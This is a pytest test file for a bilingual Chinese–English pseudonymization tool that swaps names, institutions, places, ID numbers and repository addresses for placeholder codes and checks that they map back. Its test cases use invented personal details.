    ("Booked a room at Premier Inn", "Booked a room at Premier Inn"),
    ("NHS appointment letter", "NHS appointment letter"),
    ("Royal Hotel", "Royal Hotel"),
    ("Cheap Hotel Deals in Manchester", "Cheap Hotel Deals in Manchester"),
    ("Hotel Booking Confirmation", "Hotel Booking Confirmation"),
    ("Didsbury Premier Inn booking", "Didsbury Premier Inn booking"),
    ("University of Edinburgh", "University of Edinburgh"),
    ("Hilton Hotel", "Hilton Hotel"),
    ("Sixth Form College application", "Sixth Form College application"),
    ("Leisure Centre swim", "Leisure Centre swim"),
    ("Rotary Club meeting", "Rotary Club meeting"),
    ("Book Club meets on Thursday", "Book Club meets on Thursday"),
    ("Rivoli, Hotel Vienna", "Rivoli, Hotel Vienna"),
])
def test_english_unit_names_found_by_rules(text, out):
    assert code(text, ()) == out


@pytest.mark.parametrize("text, entities, out", [
    # 列了英文全称：去掉尾巴剩下的名字单写也换（不是英文常用词、不是公开的名字）
    ("Fernhill is lovely", [("机构", "Fernhill Primary School")], "<机构1> is lovely"),
    ("孩子在 Fernhill 上学", [("机构", "Fernhill Primary School")], "孩子在 <机构1> 上学"),
    ("Dinner at Marigold on Saturday", [("公司", "Marigold Hotel")], "Dinner at <公司1> on Saturday"),
    ("Rivoli confirmed", [("公司", "Hotel Rivoli")], "<公司1> confirmed"),
    ("Northbridge open day", [("机构", "University of Northbridge")], "<机构1> open day"),
    ("Kestrel sent the invoice", [("公司", "Kestrel Group Ltd")], "<公司1> sent the invoice"),
    ("Whitcombe rang", [("机构", "Whitcombe Medical Centre")], "<机构1> rang"),
    ("See you at Larkfield", [("机构", "Larkfield Academy")], "See you at <机构1>"),
    ("Thistle is closed on Mondays", [("公司", "Thistle Bakery")], "<公司1> is closed on Mondays"),
    ("Kingfisher newsletter came today", [("机构", "Kingfisher Swim Club")], "<机构1> newsletter came today"),
    # 不换：小写夹在英文句子里的、常用词、公开的名字
    ("a marigold in the garden", [("公司", "Marigold Hotel")], "a marigold in the garden"),
    ("Met Sam at Park for coffee", [("公司", "Park Hotel")], "Met Sam at Park for coffee"),
    ("Royal Mail delivery", [("机构", "Royal Primary School")], "Royal Mail delivery"),
    ("the green lane is muddy", [("机构", "Green Lane Surgery")], "the green lane is muddy"),
    ("Booked Premier Inn", [("公司", "Premier Inn Didsbury")], "Booked Premier Inn"),
    ("Edinburgh is cold", [("机构", "University of Edinburgh")], "Edinburgh is cold"),
    ("the willow tree", [("机构", "Willowbrook Primary School")], "the willow tree"),
    ("kestrel spotted in the field", [("公司", "Kestrel Group Ltd")], "kestrel spotted in the field"),
    ("a thistle in the field", [("公司", "Thistle Bakery")], "a thistle in the field"),
    ("Grand opening", [("公司", "Grand Hotel")], "Grand opening"),
])
def test_bare_english_unit_names(text, entities, out):
    assert code(text, entities) == out


@pytest.mark.parametrize("text, entities, out", [
    # 列了中文全称：去掉尾巴、种类、城市剩下的名字也换
    ("明德那边放假了", [("机构", "明德实验小学")], "<机构1>那边放假了"),
    ("老婆在启岚实习", [("公司", "杭州启岚科技有限公司")], "老婆在<公司1>实习"),
    ("下午去仁和复查", [("机构", "仁和口腔医院")], "下午去<机构1>复查"),
    ("翠湖的发票还没到", [("公司", "苏州翠湖公司")], "<公司1>的发票还没到"),
    ("老街坊几点关门", [("公司", "成都老街坊餐厅")], "<公司1>几点关门"),
    ("青藤的人来了", [("公司", "青藤集团")], "<公司1>的人来了"),
    ("墨川发来了合同", [("公司", "墨川文化传媒有限公司")], "<公司1>发来了合同"),
    ("树人下周放假", [("机构", "成都树人外国语学校")], "<机构1>下周放假"),
    ("济世堂的号挂上了", [("机构", "济世堂中医门诊部")], "<机构1>的号挂上了"),
    ("鹤汀订好了", [("公司", "鹤汀民宿")], "<公司1>订好了"),
    # 不换：剩下的是常用词、城市、泛称
    ("阳光很好", [("机构", "阳光幼儿园")], "阳光很好"),
    ("杭州下雨了", [("机构", "杭州第一人民医院")], "杭州下雨了"),
    ("未来几天", [("机构", "未来小学")], "未来几天"),
    ("希望能去", [("公司", "希望科技有限公司")], "希望能去"),
    ("实验做完了", [("机构", "实验小学")], "实验做完了"),
    ("人民的名义", [("机构", "人民医院")], "人民的名义"),
    ("东方明珠", [("机构", "东方医院")], "东方明珠"),
    ("北京天气", [("机构", "北京大学")], "北京天气"),
    ("春天来了", [("机构", "春天小学")], "春天来了"),
    ("快乐的一天", [("公司", "快乐科技有限公司")], "快乐的一天"),
])
def test_bare_chinese_unit_names(text, entities, out):
    assert code(text, entities) == out


@pytest.mark.parametrize("text, entities, out", [
    # 名校、名院不在公开名单里：跟他、家里人有关的再有名也先换（第 21 轮定的），列了的照换
    ("女儿在复旦大学读研", [("机构", "复旦大学")], "女儿在<机构1>读研"),
    ("我妈在北京协和医院住院", [("机构", "北京协和医院")], "我妈在<机构1>住院"),
    ("儿子拿到了 Imperial College London 的 offer", [("机构", "Imperial College London")], "儿子拿到了 <机构1> 的 offer"),
    ("复旦那边说下周开学", [("机构", "复旦大学")], "<机构1>那边说下周开学"),
    # 不列：照程序认单位名的规矩，名字里有不常用的一段就换；城市、省加种类的，名字是常用词的不换
    ("女儿在复旦大学读研", (), "女儿在<机构1>读研"),
    ("我妈在北京协和医院住院", (), "我妈在<机构1>住院"),
    ("他考上了清华大学", (), "他考上了<机构1>"),
    ("Stanford University", (), "<机构1>"),
    ("北京大学的录取线", (), "北京大学的录取线"),
    ("中山大学附属医院", (), "中山大学附属医院"),
    ("University of Oxford", (), "University of Oxford"),
    ("儿子拿到了 Imperial College London 的 offer", (), "儿子拿到了 Imperial College London 的 offer"),
])
def test_famous_schools_and_hospitals(text, entities, out):
    assert code(text, entities) == out


def test_guessed_unit_names_are_recorded():
    """程序认的单位名记进 guessed（以后交给判断名字），列了的、词典里有的不记；plain_name 照样当名字。"""
    p = Pseudonymizer(Codebook(), Dictionary([("公司", ["墨川传媒"])]), 1, [("机构", "仁和口腔医院")])
    out = p.final_check(p.apply("孩子在明德小学，下午去仁和口腔医院，墨川传媒的人和 Kestrel Group Ltd 也来；明德那边放假"))
    assert out == "孩子在<机构1>,下午去<机构2>,<公司2>的人和 <公司1> 也来;<机构1>那边放假"
    assert p.guessed == [("机构", "明德小学"), ("公司", "Kestrel Group Ltd")]
    assert plain_name("明德小学") and plain_name("Kestrel Group Ltd")


@pytest.mark.parametrize("text, entities, out", [
    # 地名后面的县、区、乡、镇、村：并进代号
    ("老家在临桂县", [("地点", "临桂")], "老家在<地点2>"),
    ("龙潭乡的老房子", [("地点", "龙潭")], "<地点2>的老房子"),
    # 再跟着单位的尾巴：整个是一个单位
    ("大坪村村委会", [("地点", "大坪")], "<机构1>"),
    ("大坪村委会盖章", [("地点", "大坪")], "<机构1>盖章"),           # 「村委会」不拆成「村」「委会」
    ("沙溪镇政府", [("地点", "沙溪")], "<机构1>"),
    ("临桂区人民医院", [("地点", "临桂")], "<机构1>"),
    ("在 Shicheng County 出生", [("地点", "Shicheng")], "在 <地点2> 出生"),
    # 不并：一个词的头一个字
    ("临桂县城里", [("地点", "临桂")], "<地点1>县城里"),
    ("临桂区别很大", [("地点", "临桂")], "<地点1>区别很大"),
    ("大坪村民", [("地点", "大坪")], "<地点1>村民"),
    ("沙溪镇上的集市", [("地点", "沙溪")], "<地点1>镇上的集市"),
    ("临桂市场", [("地点", "临桂")], "<地点1>市场"),
    # 列的地名带着县、乡、镇、村，文里只写了前面的名字：同一个代号
    ("过年回临桂", [("地点", "临桂县")], "过年回<地点1>"),
    ("龙潭的老房子，龙潭乡", [("地点", "龙潭乡")], "<地点1>的老房子,<地点1>"),
    ("我从大坪来", [("地点", "大坪村")], "我从<地点1>来"),
    ("周庄的米糕", [("地点", "周庄镇")], "<地点1>的米糕"),
    ("石城的脐橙", [("地点", "石城县")], "<地点1>的脐橙"),
    # 不换：剩下的是常用词、公开的名字，或者是一个更长的词的一部分
    ("世界和平", [("地点", "和平乡")], "世界和平"),
    ("新华书店", [("地点", "新华镇")], "新华书店"),
    ("龙潭虎穴", [("地点", "龙潭乡")], "龙潭虎穴"),
    ("东山再起", [("地点", "东山村")], "东山再起"),
    ("胜利在望", [("地点", "胜利村")], "胜利在望"),
    ("长安街", [("地点", "长安镇")], "长安街"),
])
def test_county_town_and_village(text, entities, out):
    assert code(text, entities) == out


def test_cut_names_in_the_last_look():
    """再看一遍列的也一样：单位名不切开，地名去掉县乡镇村的同一个代号。"""
    p = Pseudonymizer(Codebook(), Dictionary([]), 1)
    assert p.scan("住在Hotel Rivoli Vienna，回临桂", [("公司", "Rivoli"), ("地点", "临桂县")]) == "住在<公司2>,回<地点1>"


def test_titles_in_the_last_look():
    """再看一遍列的、别的对话的对照表里的也一样。"""
    p = Pseudonymizer(Codebook(), TITLED, 1)
    assert p.scan("问<人物9>和王老师", [("人物", "王老师")]) == "问<人物9>和<人物1>"
    assert code("班主任 Mrs Grace Okafor", (), TITLED, others=[("人物", "Mrs Grace Okafor")]) == "班主任 Mrs <人物1>"


@pytest.mark.parametrize("text, entities, out", [
    ("班主任在 Year 3 Willow 班，周四开会", [("机构", "Willow 班")], "班主任在 <机构1>,周四开会"),
    ("在Year 3 Willow班开会", [("机构", "Year 3 Willow")], "在<机构1>开会"),
    ("三年级 Willow 班家长群", [("机构", "Willow")], "<机构1>"),                 # 群名的尾巴也并进去
    ("Year 3 Willow 班的家长会", [], "<机构1>的家长会"),                       # 年级、班名、班
    ("在 Year 3 Willow 班,学号", [("地点", "Year 3 Willow")], "在 <机构1>,学号"),            # 模型把班级列成过地点
    ("三年级 2 班的家长会", [], "<机构1>的家长会"),
    ("三年级2班的家长会", [("机构", "2班")], "<机构1>的家长会"),
    ("三年级（2）班、初二3班", [], "<机构1>、<机构2>"),
    ("Year 3, Class 2B 的家长会", [], "<机构1> 的家长会"),
    # 「班主任」「班级」的「班」不并；人的代号不并
    ("Year 3 Willow班主任是谁", [("机构", "Year 3 Willow")], "<机构1>班主任是谁"),
    ("三年级 江小满来了", [("人物", "江小满")], "三年级 <人物1>来了"),
    ("女儿上三年级，Year 3", [], "女儿上三年级,Year 3"),
])
def test_grade_goes_into_the_class_code(text, entities, out):
    """年级和「班」并进班级的代号：整个是一个代号，换回是原来的写法。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, entities)
    got = p.final_check(p.apply(text))
    assert re.sub(r"机构[0-9]+", "机构", got) == re.sub(r"机构[0-9]+", "机构", out)
    assert CODE_RE.sub(lambda m: p.book.value(m.group()), got) == normalize(text)


@pytest.mark.parametrize("text, dictionary, entities, out", [
    # 学校、班名后面的班、群
    ("明德小学三(2)班家长群：明天穿校服", [("机构", ["明德小学"])], [], "<机构2>:明天穿校服"),
    ("明德小学家校群", [("机构", ["明德小学"])], [], "<机构2>"),
    ("Larkfield Primary 三年级家长群 有 12 条新消息", [("机构", ["Larkfield Primary"])], [], "<机构2> 有 12 条新消息"),
    ("Larkfield Primary PTA: cake sale", [("机构", ["Larkfield Primary"])], [], "<机构2>: cake sale"),
    ("明德小学三年级的学生", [("机构", ["明德小学"])], [], "<机构2>的学生"),
    ("Year 3 Willow 班", [], [("人物", "Willow")], "<机构1>"),                 # 人名夹在年级和「班」中间：是班名
    # 公司的法律后缀
    ("合同方：Kessler Logistik GmbH", [], [("公司", "Kessler Logistik")], "合同方:<公司2>"),
    ("Kessler Logistik GmbH & Co. KG", [], [("公司", "Kessler Logistik GmbH")], "<公司2>"),
    ("付款给 Vantor Systems B.V.", [], [("公司", "Vantor Systems")], "付款给 <公司2>"),
    ("启岚科技（杭州）有限公司 11 月工资条", [("公司", ["启岚科技"])], [], "<公司2> 11 月工资条"),
    # 不并的
    ("明德小学会通知", [("机构", ["明德小学"])], [], "<机构1>会通知"),
    ("明德小学班主任", [("机构", ["明德小学"])], [], "<机构1>班主任"),
    ("Alice Wang 三年级", [("人物", ["Alice Wang"])], [], "<人物1> 三年级"),
])
def test_class_group_and_company_tails_join_the_code(text, dictionary, entities, out):
    """班、群、法律后缀并进前面的代号，换回是原来的写法（词典里写了的，名字换回词典的写法）。"""
    p = Pseudonymizer(Codebook(), Dictionary(dictionary), 1, entities)
    got = p.final_check(p.apply(text))
    assert re.sub(r"(机构|公司|人物)[0-9]+", r"\1", got) == re.sub(r"(机构|公司|人物)[0-9]+", r"\1", out)
    assert CODE_RE.sub(lambda m: p.book.value(m.group()), got) == normalize(text)


@pytest.mark.parametrize("text", [
    "罚单号 4402 1188 3021 7765，请在 15 天内缴纳", "罚单号：0058 1461 1891 8583", "Penalty notice 0074-8962-3172-3498 issued",
    "罚单号 7549 5282 2129 8375", "违章编号 8574 0090 3662 0498 7323 已处理", "Ref 1788 0021 5810 due 3 Jan",
])
def test_grouped_long_numbers_are_one_code(text):
    """四位一组的长号码：卡号、国际电话的规则不从中间切走几组，整串是一个代号。"""
    got = code(text, ())
    assert len(CODE_RE.findall(got)) == 1 and not re.search(r"[0-9]{4}(?![0-9]* 天)", re.sub(r"[0-9]{1,2} (?:天|Jan)", "", got))


@pytest.mark.parametrize("text, entities, out", [
    ("git clone git@github.com:jdoe/orion-api.git", [], "git clone <网址1>"),
    ("git clone git@github.com:jdoe/orion-api.git", [("项目", "git@github.com:jdoe/orion-api.git")], "git clone <网址1>"),
    ("remote: git@gitlab.lanternhq.io:infra/lantern-api.git", [], "remote: <网址1>"),
    ("ssh://git@git.tideledger.dev:2222/core/tide-ledger.git", [], "<网址1>"),
    ("写信给 jdoe@example.com：", [], "写信给 <邮箱1>:"),                        # 邮箱照旧
])
def test_git_ssh_address_is_one_code(text, entities, out):
    p = Pseudonymizer(Codebook(), Dictionary(), 1, entities)
    got = p.final_check(p.apply(text))
    assert got == out and CODE_RE.sub(lambda m: p.book.value(m.group()), got) == normalize(text)


@pytest.mark.parametrize("text, entity, value", [
    ("她在 Northbridge大学读书", ("机构", "University of Northbridge"), "University of Northbridge"),
    ("他是 Northbridge 大学的博士", ("机构", "University of Northbridge"), "University of Northbridge"),
    ("我们都在 Ashworth University 读过书", ("机构", "University of Ashworth"), "University of Ashworth"),
    ("Offer from the University of Ashworth", ("机构", "Ashworth大学"), "Ashworth大学"),
    ("女儿在 Fallowmere小学上三年级", ("机构", "Fallowmere Primary School"), "Fallowmere Primary School"),
    ("在 Hollins Grove诊所看的", ("机构", "Hollins Grove Medical Centre"), "Hollins Grove Medical Centre"),
    ("Kingsmere医院复查", ("机构", "Kingsmere Hospital"), "Kingsmere Hospital"),
    ("我是爱丁堡大学毕业的", ("机构", "University of Edinburgh"), "University of Edinburgh"),       # 城市名照公开名单译
    ("My degree is from the University of Manchester", ("机构", "曼彻斯特大学"), "曼彻斯特大学"),
])
def test_listed_school_written_the_other_way(text, entity, value):
    """列的英文校名、院名，文里写成「X大学」「X医院」（反过来也一样）：用同一个代号，换回是列的那个写法。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, [entity])
    got = p.final_check(p.apply(text))
    assert [m.group() for m in CODE_RE.finditer(got)] == ["<机构1>"] and p.book.value("<机构1>") == value


@pytest.mark.parametrize("text, out", [
    ("姓王的那个人又打电话来了", "<姓名1>那个人又打电话来了"),
    ("那个姓黄的说明天来", "那个<姓名1>说明天来"),
    ("姓欧阳的发来合同", "<姓名1>发来合同"),
    ("老师姓王,教数学", "老师姓王,教数学"),
    ("姓名和出生日期都要填", "姓名和出生日期都要填"),
])
def test_known_surname_as_xing_de(text, out):
    """认得的人被叫成「姓王的」：连「姓」「的」一起换，换回原来的写法。"""
    d = Dictionary([("人物", ["王建军"]), ("人物", ["黄丽娟"]), ("人物", ["欧阳文静"])])
    assert code(text, (), d) == out


@pytest.mark.parametrize("text, out", [
    ("其中「出生日期」填了 1962-07-08、「家庭住址」填了杭州", "其中「出生日期」填了 <日期1>、「家庭住址」填了杭州"),
    ("「基本信息 / 出生日期」填了 1962-07-08(来自 f9)", "「基本信息 / 出生日期」填了 <日期1>(来自 f9)"),
    ("「生日」是 7 月 8 日", "「生日」是 <生日1>"),
    ("「紧急联系人」填了魏清河", "「紧急联系人」填了<人物1>"),
    ("基本信息填了姓 WANG、名 XIULAN", "基本信息填了姓 <姓名1>、名 <姓名2>"),
    ("「基本信息」填了:姓WANG、名XIULAN", "「基本信息」填了:姓<姓名1>、名<姓名2>"),
])
def test_label_closed_by_a_quote_then_filled(text, out):
    """Qwen 改写办过的事：标签带着引号、后面跟「填了」，姓直接连着拼音。"""
    assert code(text, ()) == out


def test_longer_name_wins_over_an_earlier_code():
    """先换了「Marlo」，这一轮才知道「Marlo 合唱团」：历史里的「<Marlo> 合唱团」整个换成长名字的代号。"""
    book = Codebook()
    p = Pseudonymizer(book, Dictionary(), 1, [("人物", "Marlo")])
    first = p.final_check(p.apply("Marlo 合唱团周六排练"))
    assert first == "<人物1> 合唱团周六排练"
    p = Pseudonymizer(book, Dictionary(), 2, [("机构", "Marlo 合唱团")])
    assert p.final_check(p.apply(first, coded=True)) == "<机构1>周六排练"
    assert book.value("<机构1>") == "Marlo 合唱团"
    p = Pseudonymizer(book, Dictionary(), 3, [("机构", "Marlo 合唱团")])
    assert p.final_check(p.apply("<人物1> 来了", coded=True)) == "<人物1> 来了"                 # 只有代号、没有露着的字：不动


def test_grade_goes_into_the_code_in_the_last_look():
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    got = p.scan("班主任 Mrs X,Year 3 Willow 班。", [("机构", "Willow 班")])
    assert CODE_RE.sub("#", got) == "班主任 Mrs X,#。"


def test_people_named_like_cities():
    """和城市同名的人照换（城市名单不放过类型是人物的）；和本地的镇、区同名的城市（「朝阳」）列成地点也照换，别的城市列成地点不换。"""
    assert code("朝阳说下周来", (("人物", "朝阳"),)) == "<人物1>说下周来"
    assert code("朝阳说下周来", (("地点", "朝阳"),)) == "<地点1>说下周来"
    assert code("海东说下周来", (("地点", "海东"),)) == "海东说下周来"
    assert code("朝阳今天下雨", (), others=[("人物", "朝阳")]) == "朝阳今天下雨"              # 只在列了他的那个对话里换
    book = Codebook([{"code": "<人物1>", "category": "人物", "value": "朝阳", "turn": 1}])
    assert Pseudonymizer(book, Dictionary(), 2).apply("朝阳哪天来") == "<人物1>哪天来"
    assert code("在微信上说", (("人物", "微信"),)) == "在<人物1>上说"            # 和软件同名的，列成人物就当是人
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    assert p.scan("朝阳说下周回杭州", [("人物", "朝阳"), ("地点", "杭州")]) == "<人物1>说下周回杭州"


def test_public_names_are_left_alone():
    """人人都知道的名字、城市：本地模型列了、别的对话里有都不换；词典里写了的、这个对话里已经有代号的照换。"""
    assert code("在微信上问杭州的天气", entities=[("公司", "微信"), ("地点", "杭州")]) == "在微信上问杭州的天气"
    assert code("在微信上问", entities=(), others=[("公司", "微信")]) == "在微信上问"
    book = Codebook([{"code": "<公司1>", "category": "公司", "value": "微信", "turn": 1}])
    p = Pseudonymizer(book, Dictionary(), 2)
    assert p.final_check(p.apply("在微信上问")) == "在<公司1>上问"
    assert code("在微信上问", entities=(), dictionary=Dictionary([("公司", ["微信"])])) == "在<公司1>上问"
    # 地名由几个公开的地名拼成的也不换；单位要整个在名单里
    assert code("寄到浙江省杭州市，Tesco Clubcard 积分", entities=[("地点", "浙江省杭州市"), ("公司", "Tesco Clubcard")]) == \
        "寄到浙江省杭州市,<公司1> 积分"
    assert code("买了 LEGO City Fire Station", entities=[("单号", "LEGO City Fire Station")]) == "买了 LEGO City Fire Station"          # 没有数字的不是单号
    assert code("在 Kwik Fit Didsbury 修车", entities=[("公司", "Kwik Fit Didsbury")]) == "在 <公司1> 修车"



@pytest.mark.parametrize("text, entities, out", [
    ("用招行卡付了，招商银行储蓄卡也行", [("公司", "招行卡"), ("公司", "招商银行储蓄卡")], "用#付了,#也行"),
    ("在英国签证网站交了表，又上顺丰官网看了", [("机构", "英国签证网站"), ("公司", "顺丰官网")], "在#交了表,又上#看了"),
    ("住 Premier Inn Edinburgh City Centre", [("地点", "Premier Inn Edinburgh City Centre")], "住 #"),
    ("女儿的少儿游泳课改到周六", [("项目", "少儿游泳课")], "女儿的#改到周六"),
    ("填 Standard Visitor visa，改 budget-2027.xlsx", [("项目", "Standard Visitor visa"), ("项目", "budget-2027.xlsx")], "填 #,改 #"),
    ("Admiral car insurance renewal 到了", [("公司", "Admiral car insurance renewal")], "# 到了"),
])
def test_names_built_from_common_words_are_coded(text, entities, out):
    """列成公司、机构、项目、地点的，几个公开的词、平常的词拼得出来也照换：「英语少儿舞蹈」也可能是一家店。"""
    assert CODE_RE.sub("#", code(text, entities)) == out
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    assert CODE_RE.sub("#", p.scan(normalize(text), entities)) == out


@pytest.mark.parametrize("text, entities", [
    ("给妈妈买了荣泰按摩椅 A60，用了 £12.50 代金券", [("号码", "荣泰按摩椅 A60"), ("号码", "£12.50 代金券")]),
    ("从 Waverley 走过去", [("地点", "Waverley")]),
    ("在 Piccadilly 取", [("地点", "Piccadilly")]),
    ("妈妈在心内科复查", [("机构", "心内科")]),
    ("在 visas-immigration.service.gov.uk 填表", [("机构", "visas-immigration.service.gov.uk")]),
    ("team 说改好了", [("机构", "team")]),
    ("1 月 20 日曼彻斯特飞上海，MAN→PVG", [("地点", "曼彻斯特飞上海"), ("人物", "曼彻斯特"), ("地点", "MAN→PVG")]),
    ("在你的MacBook-Pro上打开 Your Orders", [("设备", "你的MacBook-Pro"), ("账号", "Your Orders")]),
    ("奥数班周六上课，三年级重点班周日", [("机构", "奥数班"), ("机构", "三年级重点班")]),
])
def test_common_things_are_not_names(text, entities):
    """整个是一个普通的词、公开的地方、公开网站；列成号码的商品和金额：本地模型列了、再看一遍列了、别的对话里有，都不换。"""
    assert code(text, entities) == normalize(text) and "<" not in code(text, (), others=entities)
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    assert p.scan(normalize(text), entities) == normalize(text)


@pytest.mark.parametrize("text, entities, out", [
    ("用招行卡 6214 8312 0045 6633 付的", [("银行卡", "招行卡 6214 8312 0045 6633")], "用# 付的"),
    ("在湖滨绣坊官网下的单", [("公司", "湖滨绣坊官网")], "在#下的单"),
    ("王老师钢琴课改到周三，Lily钢琴课不变", [("项目", "王老师钢琴课"), ("项目", "Lily钢琴课")], "#改到周三,#不变"),
    ("妈妈在协和心内科复查", [("机构", "协和心内科")], "妈妈在#复查"),
    ("寄到杭州阳光花园", [("地点", "杭州阳光花园")], "寄到杭州#"),
    ("在 Riverside Dental 洗牙", [("机构", "Riverside Dental")], "在 # 洗牙"),
    ("在李明的MacBook-Pro上", [("设备", "李明的MacBook-Pro")], "在#上"),
])
def test_private_names_with_common_words_are_still_coded(text, entities, out):
    assert CODE_RE.sub("#", code(text, entities)) == out


def test_shared_volume_and_kind_of_class():
    """共享盘「/Volumes/team」、「重点班」「补习班」这种班不换；有名字的盘、班照换。"""
    assert code("共享盘 /Volumes/team/larch/weekly.md", ()) == "共享盘 /Volumes/team/larch/weekly.md"
    assert code("移动硬盘 /Volumes/Lily Backup/x", ()) == "移动硬盘 /Volumes/<路径1> Backup/x"
    assert code("三年级重点班的名单，四年级补习班也要", ()) == "三年级重点班的名单,四年级补习班也要"
    assert code("三年级向日葵班的名单", ()) == "<机构1>的名单"


def test_one_word_name_only_when_capitalised():
    """一个英文词的班、公司、地方名（Willow）：小写的英文句子里的「willow tree」不换；夹在中文里的、句首后面只跟一个英文词的照换。"""
    assert code("A willow tree near Willow class", (("机构", "Willow"),)) == "A willow tree near <机构1> class"
    assert CODE_RE.sub("#", code("在 willow 班的群里说", (("机构", "Willow"),))) == "在 #的群里说"
    assert code("willow tree in the garden", (("机构", "Willow"),)) == "willow tree in the garden"     # 句首、后面两个小写的词
    assert code("lantern team 说周五交", (("公司", "Lantern"),)) == "<公司1> team 说周五交"
    assert code("the willow tree in Year 3 Willow class", (("机构", "Year 3 Willow"),)) == "the willow tree in <机构1> class"


_DASHES = ["-", "‐", "‑", "‒", "–", "—", "−"]


@pytest.mark.parametrize("text", [f"KF{l}{d}{r}0183 是他的工号" for d in _DASHES for l, r in (("", ""), (" ", " "), (" ", ""), ("", " "))]
                         + ["KF 0183 是他的工号", "工号 KF – 0183", "工号 KF—0183,部门 IT", "员工卡:工号 KF -0183,部门 IT"])
@pytest.mark.parametrize("entity", [("号码", "KF"), ("号码", "0183"), ("编号", "KF"), ("编号", "0183"), ("证件", "KF")])
def test_id_with_a_dash_or_space_is_one_code(text, entity):
    """工号这种字母和数字中间夹着横线（各种横线，两边可以有空格）、空格的：只列了一截也整个换，字母、数字都不露。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, [entity])
    got = p.final_check(p.apply(text))
    assert "KF" not in got and "0183" not in got and len(CODE_RE.findall(got)) == 1
    assert CODE_RE.sub(lambda m: p.book.value(m.group()), got) == normalize(text)


def test_labels_before_a_number_stay_outside():
    """号码前面的说明、公开的名字（NHS、ID、UK）不并进号码的代号；列成号码的说明（「UTR」）不换。"""
    assert code("NHS 48577734 是他的", (("号码", "48577734"),)) == "NHS <号码1> 是他的"
    assert code("ID 0183 是他的", (("号码", "0183"),)) == "ID <号码1> 是他的"
    assert code("UTR 号是 1234567890", (("号码", "UTR"),)) == "UTR 号是 <号码1>"


@pytest.mark.parametrize("text, entity, out", [
    ("周末去喜洲古镇，再去大理", ("地点", "Xizhou Town"), "周末去<地点1>,再去大理"),
    ("周末去喜洲吃粑粑", ("地点", "Xizhou Town"), "周末去<地点1>吃粑粑"),
    ("先到沙溪", ("地点", "Shaxi"), "先到<地点1>"),
    ("这个周末喜欢去哪", ("地点", "Xizhou Town"), "这个周末喜欢去哪"),
])
def test_pinyin_place_found_in_hanzi(text, entity, out):
    """列的是拼音写的地名，文里写的是汉字：按读音认出来，用同一个代号。"""
    assert code(text, (entity,)) == out


def test_project_written_short():
    """项目名的缩写、连着横线的写法（列的是 Project Larch）：整个换。"""
    entities = (("项目", "Project Larch"),)
    assert code("在 proj-larch 仓库里改，larch-api 也要", entities) == "在 <项目1> 仓库里改,<项目2> 也要"          # larch-api 占得更宽，换回来还是 larch-api
    assert code("灰雁的周报", (("项目", "灰雁项目"),)) == "<项目1>的周报"


def test_scan_reuses_codes_for_short_forms():
    """再看一遍列的：是已有实体的简称就用那个代号；人人都知道的不换；新的编新代号。"""
    p = Pseudonymizer(Codebook(), Dictionary(), 1, [("公司", "青石科技")])
    text = p.final_check(p.apply("青石科技的人说青石那边周五交，Tom 也去，用微信说"))
    out = p.scan(text, [("公司", "青石"), ("人物", "Tom"), ("公司", "微信")])
    assert out == "<公司1>的人说<公司1>那边周五交,<人物1> 也去,用微信说"
    assert [(x["value"], x["code"]) for x in p.scanned] == [("Tom", "<人物1>")]           # 「青石」换代号时已经认了（_org_bare）
    # 号码类却没有数字的（是名称）、金额：不换
    p = Pseudonymizer(Codebook(), Dictionary(), 1)
    out = p.scan("学号和 NHS 号多少？罚了 £35 和 612.30，学号 FPS-2214", [("号码", "学号"), ("证件", "NHS 号"), ("号码", "£35"),
                                                                       ("号码", "612.30"), ("号码", "FPS-2214")])
    assert out == "学号和 NHS 号多少?罚了 £35 和 612.30,学号 <号码1>"


def test_long_numbers_and_ids_fall_back():
    """兜底：7 位以上的数字、数字多的混合编号都换掉；日期、金额、版本号不换。"""
    assert code("订单 1765238400000，第 2 页") == "订单 <号码1>,第 2 页"
    assert code("快递 YT1234567890 和 77 1234 5678") == "快递 <编号1> 和 <号码1>"
    assert code("文件 IMG_20241208_123456.jpg") == "文件 <编号1>.jpg"
    assert code("2026-12-08 共 3 人，金额 ¥12,345") == "2026-12-08 共 3 人,金额 ¥12,345"


def test_random_strings():
    assert is_random("Xq7Rb2Lm9Tz4Kw8Pv3Ny6Hc1Jd5Fg0Sa")
    assert is_random("0123456789abcdef0123456789abcdef")
    assert not is_random("getUserProfileById2024Handler")
    assert not is_random("text-embedding-3-small-final")
    assert not is_random("ThisIsALongCamelCaseName2")
    assert not is_random("Abc_12_ABCD_EFG_3-4_Ab1_Ab2xyz")             # 几小段连起来的文件名、编号


# ───────────── 名字 ─────────────

@pytest.mark.parametrize("text, out", [
    ("張三昨天來了", "<人物1>昨天來了"),                       # 繁体
    ("张\u200b三和张\u2060三", "<人物1>和<人物1>"),             # 夹零宽字符
    ("Zhāng Sān 说", "<人物1> 说"),                         # 带声调的拼音
    ("张/三说、张，三", "<人物1>说、<人物1>"),                   # 中间夹标点
    ("Zhang, San 和 San Zhang、ZHANG-SAN", "<人物1> 和 <人物1>、<人物1>"),
    ("zhangsan88 和 limingzhou_1990", "<账号1> 和 <账号2>"),       # 嵌在用户名里：整个词是一个账号，换回来还是它
    ("Nana Ouyang 和 Ouyang Nana", "<人物1> 和 <人物1>"),     # 复姓，两种顺序
    ("Zhang Yue 和 Zhang Le", "<人物1> 和 <人物1>"),          # 名字里的多音字
    ("妈妈 Li Xiaohong 打电话", "妈妈 <其他1> 打电话"),          # 自起的节也认拼音
    ("李明的 MacBook Pro", "你的 MacBook Pro"),
    ("平安夜去平安银行，GitHub 上", "平安夜去平安银行,GitHub 上"),  # 「不换」
    ("蓝鲸计划进展", "<其他1>进展"),                           # 「待确认」出现了就换
    ("老李明天来，张三丰也来", "老你天来,<人物1>丰也来"),          # 一个名字是另一个的一部分：多换
])
def test_name_variants(text, out):
    assert code(text, entities=(), dictionary=D) == out


def test_code_shaped_text_is_still_checked():
    """长得像代号、但不在这本对照表里的：照常查，里面的名字照样换。"""
    out = code("<张三 1> 和 ＜盈科资本 3＞", entities=(), dictionary=D)
    assert "张三" not in out and "盈科资本" not in out


def test_final_check_uses_every_source():
    # 本地模型列了，但这一轮只以别的写法出现
    assert code("Wang Wu 下午打过电话", entities=[("人物", "王五")]) == "<人物1> 下午打过电话"
    assert code("趙六", entities=[("人物", "赵六")]) == "<人物1>"
